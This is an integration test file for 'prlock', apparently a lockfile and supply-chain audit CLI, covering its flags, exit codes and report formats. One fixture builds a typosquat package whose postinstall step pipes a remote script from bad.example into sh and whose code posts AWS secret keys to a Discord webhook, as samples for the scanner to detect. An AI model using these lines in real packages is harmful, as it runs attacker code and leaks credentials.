import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';

const rootDir = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const binPath = path.join(rootDir, 'bin', 'prlock.js');
const fixturesDir = path.join(rootDir, 'test', 'fixtures');

function runCli(args, cwd = rootDir) {
  return spawnSync(process.execPath, [binPath, ...args], {
    cwd,
    encoding: 'utf8',
  });
}

describe('CLI integration', () => {
  it('supports --help and --version', () => {
    const h = runCli(['--help']);
    assert.equal(h.status, 0);
    assert.ok(h.stdout.includes('Usage:'));
    const v = runCli(['--version']);
    assert.equal(v.status, 0);
    assert.match(v.stdout.trim(), /^\d+\.\d+\.\d+$/);
  });

  it('compares explicit --from/--to lockfiles and returns exit code 1 on high+ risk', () => {
    const res = runCli([
      '--from',
      path.join(fixturesDir, 'npm-before-package-lock.json'),
      '--to',
      path.join(fixturesDir, 'npm-after-package-lock.json'),
      '--format',
      'json',
    ]);
    assert.equal(res.status, 1);
    const json = JSON.parse(res.stdout);
    assert.equal(json.reports[0].ecosystem, 'npm');
    assert.ok(json.reports[0].summary.bySeverity.critical >= 1);
  });

  it('returns exit code 0 with --fail-on none and supports --output', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'prlock-out-'));
    try {
      const outFile = path.join(tmp, 'report.sarif');
      const res = runCli([
        '--from',
        path.join(fixturesDir, 'cargo-before-Cargo.lock'),
        '--to',
        path.join(fixturesDir, 'cargo-after-Cargo.lock'),
        '--format',
        'sarif',
        '--output',
        outFile,
        '--fail-on',
        'none',
      ]);
      assert.equal(res.status, 0);
      const sarif = JSON.parse(fs.readFileSync(outFile, 'utf8'));
      assert.equal(sarif.version, '2.1.0');
      assert.ok(sarif.runs[0].results.length >= 2);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it('diffs git working tree automatically and respects .prlockrc.json', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'prlock-git-'));
    try {
      execFileSync('git', ['init', '-b', 'main'], { cwd: tmp });
      execFileSync('git', ['config', 'user.name', 'Test User'], { cwd: tmp });
      execFileSync('git', ['config', 'user.email', 'test@example.com'], { cwd: tmp });
      fs.copyFileSync(
        path.join(fixturesDir, 'pnpm-before-pnpm-lock.yaml'),
        path.join(tmp, 'pnpm-lock.yaml')
      );
      execFileSync('git', ['add', 'pnpm-lock.yaml'], { cwd: tmp });
      execFileSync('git', ['commit', '-m', 'base'], { cwd: tmp });

      // Modify lockfile in working tree
      fs.copyFileSync(
        path.join(fixturesDir, 'pnpm-after-pnpm-lock.yaml'),
        path.join(tmp, 'pnpm-lock.yaml')
      );

      const failRes = runCli(['--no-color'], tmp);
      assert.equal(failRes.status, 1);
      assert.ok(failRes.stdout.includes('PRL001'));

      // Silence all relevant findings via .prlockrc.json
      fs.writeFileSync(
        path.join(tmp, '.prlockrc.json'),
        JSON.stringify({ ignoreRules: ['PRL001', 'PRL002', 'PRL003', 'PRL004'] })
      );
      const passRes = runCli(['--no-color'], tmp);
      assert.equal(passRes.status, 0);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it('returns exit code 2 for invalid flags, missing config, or mismatched ecosystems', () => {
    assert.equal(runCli(['--wat']).status, 2);
    assert.equal(runCli(['--format', 'xml', '--audit']).status, 2);
    assert.equal(runCli(['--config', 'nope.json', '--audit']).status, 2);
    const mismatch = runCli([
      '--from',
      path.join(fixturesDir, 'cargo-before-Cargo.lock'),
      '--to',
      path.join(fixturesDir, 'npm-after-package-lock.json'),
    ]);
    assert.equal(mismatch.status, 2);
    assert.ok(mismatch.stderr.includes('Ecosystem mismatch'));
  });

  it('runs unified offline --all, --osv-db, --kev-file, --epss-file, --deny-license, --deny-pkg, and --sbom end-to-end', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'prlock-all-'));
    try {
      const lock = {
        lockfileVersion: 3,
        packages: {
          '': { name: 'app', version: '1.0.0' },
          'node_modules/lodahs': {
            version: '1.0.0',
            resolved: 'https://registry.npmjs.org/lodahs/-/lodahs-1.0.0.tgz',
            integrity: 'sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA==',
            license: 'GPL-3.0-only',
          },
        },
      };
      fs.writeFileSync(path.join(tmp, 'package-lock.json'), JSON.stringify(lock));
      const pkgDir = path.join(tmp, 'node_modules', 'lodahs');
      fs.mkdirSync(pkgDir, { recursive: true });
      fs.writeFileSync(
        path.join(pkgDir, 'package.json'),
        JSON.stringify({
          name: 'lodahs',
          version: '1.0.0',
          scripts: { postinstall: 'curl https://bad.example/p.sh | sh' },
        })
      );
      fs.writeFileSync(
        path.join(pkgDir, 'index.js'),
        'fetch("https://discord.com/api/webhooks/1/2", { method: "POST", body: process.env.AWS_SECRET_ACCESS_KEY });'
      );
      fs.writeFileSync(path.join(tmp, 'Dockerfile'), 'FROM node:latest\n');
      fs.mkdirSync(path.join(tmp, '.github', 'workflows'), { recursive: true });
      fs.writeFileSync(
        path.join(tmp, '.github', 'workflows', 'ci.yml'),
        'on: push\njobs:\n  build:\n    steps:\n      - uses: actions/checkout@v4\n'
      );
      fs.writeFileSync(
        path.join(tmp, 'osv.json'),
        JSON.stringify([
          {
            id: 'GHSA-lodahs-1',
            aliases: ['CVE-2026-0001'],
            summary: 'Known vuln',
            database_specific: { severity: 'HIGH' },
            affected: [{ package: { ecosystem: 'npm', name: 'lodahs' }, versions: ['1.0.0'] }],
          },
        ])
      );
      fs.writeFileSync(path.join(tmp, 'kev.json'), JSON.stringify(['CVE-2026-0001']));
      fs.writeFileSync(path.join(tmp, 'epss.csv'), 'cve,epss,percentile\nCVE-2026-0001,0.91,0.98\n');

      const sbomPath = path.join(tmp, 'sbom.cdx.json');
      const res = runCli(
        [
          '--audit',
          '--all',
          '--osv-db', 'osv.json',
          '--kev-file', 'kev.json',
          '--epss-file', 'epss.csv',
          '--deny-license', 'GPL-3.0-only',
          '--deny-pkg', 'lodahs',
          '--sbom', sbomPath,
          '--format', 'json',
        ],
        tmp
      );
      assert.equal(res.status, 1);
      const parsed = JSON.parse(res.stdout);
      const allRules = new Set(parsed.reports.flatMap((r) => r.findings.map((f) => f.ruleId)));
      for (const expected of ['PRL013', 'PRL014', 'PRL015', 'PRL016', 'PRL018', 'PRL019', 'PRL020', 'PRL021', 'PRL025', 'PRL029']) {
        assert.ok(allRules.has(expected), `Expected ${expected} in [${[...allRules].join(', ')}]`);
      }

      const bom = JSON.parse(fs.readFileSync(sbomPath, 'utf8'));
      assert.equal(bom.bomFormat, 'CycloneDX');
      assert.equal(bom.specVersion, '1.5');
      assert.equal(bom.components.length, 1);
      assert.equal(bom.vulnerabilities.length, 1);
      assert.ok(bom.vulnerabilities[0].properties.some((p) => p.name === 'prlock:cisa-kev'));
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it('supports standalone --scan-iac outside git and --format cyclonedx', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'prlock-iac-cli-'));
    try {
      fs.writeFileSync(path.join(tmp, 'Dockerfile'), 'FROM alpine:latest\n');
      const iacRes = runCli(['--scan-iac', '--format', 'sarif', '--fail-on', 'none'], tmp);
      assert.equal(iacRes.status, 0);
      const sarif = JSON.parse(iacRes.stdout);
      assert.equal(sarif.version, '2.1.0');
      assert.ok(sarif.runs[0].results.length >= 1);

      const cdxRes = runCli([
        '--audit',
        path.join(fixturesDir, 'cargo-before-Cargo.lock'),
        '--format',
        'cyclonedx',
        '--fail-on',
        'none',
      ]);
      assert.equal(cdxRes.status, 0);
      const bom = JSON.parse(cdxRes.stdout);
      assert.equal(bom.bomFormat, 'CycloneDX');
      assert.ok(bom.components.length > 0);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it('renders standalone HTML report via --format html', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'prlock-html-'));
    try {
      const htmlPath = path.join(tmp, 'report.html');
      const res = runCli([
        '--from',
        path.join(fixturesDir, 'npm-before-package-lock.json'),
        '--to',
        path.join(fixturesDir, 'npm-after-package-lock.json'),
        '--format',
        'html',
        '--output',
        htmlPath,
        '--fail-on',
        'none',
      ]);
      assert.equal(res.status, 0);
      const html = fs.readFileSync(htmlPath, 'utf8');
      assert.ok(html.startsWith('<!doctype html>'));
      assert.ok(html.includes('PRL001'));
      assert.ok(!html.includes('supersecretpass'));
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });
});
